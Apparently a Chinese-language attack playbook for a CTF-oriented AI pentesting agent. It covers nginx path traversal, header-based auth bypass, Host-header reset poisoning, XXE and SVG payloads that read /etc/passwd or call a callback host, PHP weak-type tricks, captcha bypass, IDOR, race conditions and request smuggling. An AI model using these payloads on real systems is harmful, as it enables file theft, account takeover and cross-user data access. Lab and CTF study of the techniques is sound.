# Web 框架解析差异与特殊协议兵器库（web_frameworks_and_parsers）

本手册供 `search_docs` 按需检索，覆盖 Nginx 解析差异、XML/SOAP/GraphQL/SVG 协议漏洞、PHP 弱类型、验证码与并发越权。每节自成完整闭环，可直接指导工具参数与测试顺序。

## Nginx off-by-slash 静态目录穿越（nginx off-by-slash alias traversal）
`alias` 未以 `/` 结尾时，`/static../` 可穿越到上级目录（Unlogic nginx 类）：探测 `GET /static../etc/passwd`、`/static../app.py`、编码变体 `%2e%2e`、双写 `..//`。确认 alias 配置差异后逐层上跳读配置/密钥/源码；命中即用 `code_inspect read_lines` 精读拿到的文件，Flag 常直接藏在源码注释或配置里。

## Nginx 路径规范化与头覆盖（nginx path normalization X-Original-URL）
前端鉴权只挡明文路径的场景：用 `..;/`（路径参数分号截断）、`/admin/.`、`/admin/..;/admin/`、大小写与尾部斜杠变体绕过 location 匹配；`X-Original-URL`/`X-Rewrite-URL` 头覆盖后端路由（`GET /x X-Original-URL: /admin`）。用 `batch_probe fuzz_payloads` 把上述变体一次并发测完对比状态码，命中 200 的管理接口直接打。

## Host 头注入与反代绕过（host header injection reverse proxy）
Host 头可控时测：密码重置链接投毒（`Host: evil` 使重置链接指向回调域名，配 `callback_listener` 收 token）、缓存投毒（`X-Forwarded-Host` 注入恶意 JS 源）、绝对 URL 重定向（`Host: internal` 探内网面板）。注意同时改 `X-Forwarded-Host`/`X-Forwarded-For` 变体，逐项观察响应差异。

## SOAP XXE 与 XML 实体（SOAP XXE XML entity injection）
SOAP 端点（`?wsdl` 探测）：信封标签闭合注入 XPath/XML 注入；XXE 用 `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>` 回显读文件，带外用 `<!ENTITY e SYSTEM "http://<回调>/x">` 配 `callback_listener`；`Content-Type: application/xml` 转换绕过 JSON-only 校验。盲 XXE 逐层试参数实体与 UTF-7 编码变体。

## GraphQL 内省与批量越权（GraphQL introspection alias batching）
`POST /graphql` 发 `{"query":"{__schema{types{name fields{name}}}}"}` 内省拿全模型；别名批量（多个同名字段合并绕过速率限制/只取第一条的校验）；参数越权（改 `id`/`userId` 枚举他人对象）；`__typename` 探测隐藏类型。用 `batch_probe` 或 `python_exec` 脚本化内省结果梳理后逐字段试 IDOR。

## SVG 上传注入（SVG upload script entity）
上传点允许 SVG 时：内嵌 `<script>` XSS（配 `callback_listener` 或 `browser_inspect` 验证 Bot）、XML 实体读文件（`<!ENTITY xxe SYSTEM "file:///etc/passwd">` 配合 `<text>&xxe;</text>` 回显）、外链 SSRF（`<image href="http://<回调>/">`）。与上传后缀/MIME/内容三层校验绕过顺序联动（见 web_patterns LFI 上传链）。

## WordPress PHP 弱类型与魔术（WordPress PHP weak type magic）
PHP 弱类型：`0e` MD5 科学计数碰撞（`240610708`/`QNKCDZO` 等）、数组传入绕过 `strcmp`/`md5`/`sha1`（`param[]=x`）、`json_decode` 后 `true == "任意串"` 布尔绕过。WordPress：插件枚举（`/wp-json/wp/v2/users` 用户名泄露、`xmlrpc.php` 爆破、`?rest_route=` 信息泄露）、常见插件已知 CVE 查 `search_docs`。综合用 `batch_probe fuzz_payloads` 批量试弱类型载荷。

## 简单图形验证码绕过与 OCR（captcha bypass OCR pytesseract）
先测逻辑缺陷：不传 captcha 参数、传空串、复用旧验证码（同一会话重放）、响应头/Cookie/HTML 注释泄露明文、验证码校验与业务解耦（改 `captcha=1` 布尔）。标准图片验证码：`python_exec` 用 `PIL` 灰度+二值化预处理后 `pytesseract.image_to_string` OCR 识别并自动提交（脚本 `save_name` 复用）；干扰线多的先降噪再识别。

## 多用户越权与并发竞态（IDOR auth_sessions race_burst TOCTOU race condition）
用 `auth_sessions` 建 `user1`/`user2` 双罐：所有对象 ID/订单号/账户地址交叉重放测水平越权；试 `X-User-Id`/`role`/`is_admin` 头与参数测垂直越权。竞态用 `batch_probe(action="race_burst", burst=20, session_name="user1")` 瞬时并发打余额扣减/优惠券核销/管理员审批（Trading Platform/Pay me Back 类），观察状态分布里非 200 或长度差异组（响应聚类会标出异常组）。

## 请求走私与缓存欺骗（request smuggling CL TE cache deception）
判定入口：存在前置代理/CDN（`Via`/`X-Cache: HIT`/响应头 `CF-Cache`）时测 CL/TE 不一致。探测载荷（`http_client` 用 raw 请求，`bash_exec` 调 `curl --http1.1 -H "Transfer-Encoding: chunked"`）：CL.TE `Content-Length: 6` + `0\r\n\r\nX`，TE.CL 反之；命中信号：响应 `400`/超时/下一个请求串染（追加请求出现在响应体）。`batch_probe fuzz_payloads` 不支持 raw，走私探测用 `python_exec` 裸 socket 逐对变体（CL+TE、TE+TE 折叠、`Transfer-Encoding: xchunked` 混淆、`Content-Length: 5, 5` 重复）。走私升级：把「毒请求」前缀注入到下一用户请求——前端 `GET /static/` 后吞掉 body，后端解析出 `/admin` 响应给受害者。缓存欺骗（Web Cache Deception）：`GET /profile/flag.css`、`/settings/nonexistent.js`——静态后缀让 CDN 按文件缓存而路由仍返回个人数据，`curl -sI` 看 `X-Cache: HIT` 后无会话复取同 URL 若回带他人数据即命中。判定：串染响应/缓存读出 `flag`；3 变体（CL.TE/TE.CL/TE 混淆）均 200 一致记 `rule_out`。

## 竞态进阶与 IDOR 自动化（race condition last byte sync IDOR automation batch_probe）
`race_burst` 局限在同步屏障齐射时补 `python_exec` 单 socket 26 字节 last-byte 同步法：打开 N 个 TCP 连接只留最后一个字节不发，计时到点用 select/线程同时发尾字节，比 race_burst 齐射更贴单包竞态（TFO/多包竞态题）。竞态目标族：双花（转账/提现）、限购（领券一次）、验证码单次消费、密码重置 token 单次使用——`burst` 逐步加到 20~30，观察响应差异组（G1..G6）里出现「两次成功」即命中，配合 `batch_probe race_burst` 状态分布交叉验证。IDOR 自动化骨架：`auth_sessions` 双罐（`user1`/`user2`）后 `python_exec` 遍历 id 1~500：用 `httpx` 同时带两罐 Cookie 对象 GET 对比响应，`user2` 罐拿到 `user1` 数据/200 即水平越权命中；`batch_probe fuzz_payloads` 不能带双会话，IDOR 枚举必须脚本（`save_name` 复用）。响应差异判据：状态码 + body 长度 + 关键字段（`username`/`email`）出现他人值。成功判定：非本人对象 200 且内容含他者标识；3 轮并发无差异组记 `rule_out` 换参数位（header/cookie 值直接当 id 用）。
